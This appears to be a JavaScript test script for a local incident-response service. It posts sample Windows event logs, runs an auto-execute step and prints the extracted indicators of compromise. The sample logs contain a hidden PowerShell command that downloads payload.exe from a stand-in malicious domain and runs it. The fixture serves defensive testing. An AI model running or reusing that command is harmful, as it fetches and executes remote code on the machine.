// Test IOC flow: create incident, check initial IOCs, run auto-execute, check final IOCs
const BASE = 'http://localhost:3000';
const sleep = (ms) => new Promise(r => setTimeout(r, ms));

const rawLogs = `2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'"
2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" CreationTime="2026-07-19T08:30:45Z"
2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"`;

// Create incident
const r = await fetch(`${BASE}/api/incidents`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ title: 'IOC Flow Test', rawLogs, autoMode: true })
});
const inc = await r.json();
console.log('Created:', inc.id, '| initial iocs:', inc.iocs?.length);
inc.iocs?.forEach(i => console.log('  initial IOC:', i.type, i.value, i.reputation));

// Run auto-execute
console.log('\nRunning auto-execute...');
const ae = await fetch(`${BASE}/api/incidents/${inc.id}/auto-execute`, {
  method: 'POST', headers: { 'Content-Type': 'application/json' }
});
const result = await ae.json();
console.log('After pipeline: status:', result.status, '| iocs:', result.iocs?.length);
result.iocs?.forEach(i => console.log('  final IOC:', i.type, i.value, i.reputation, '| source:', i.source));

// Fetch incident fresh
const r2 = await fetch(`${BASE}/api/incidents/${inc.id}`);
const fresh = await r2.json();
console.log('\nFresh fetch: iocs:', fresh.iocs?.length);
fresh.iocs?.forEach(i => console.log('  IOC:', i.type, i.value, i.reputation));

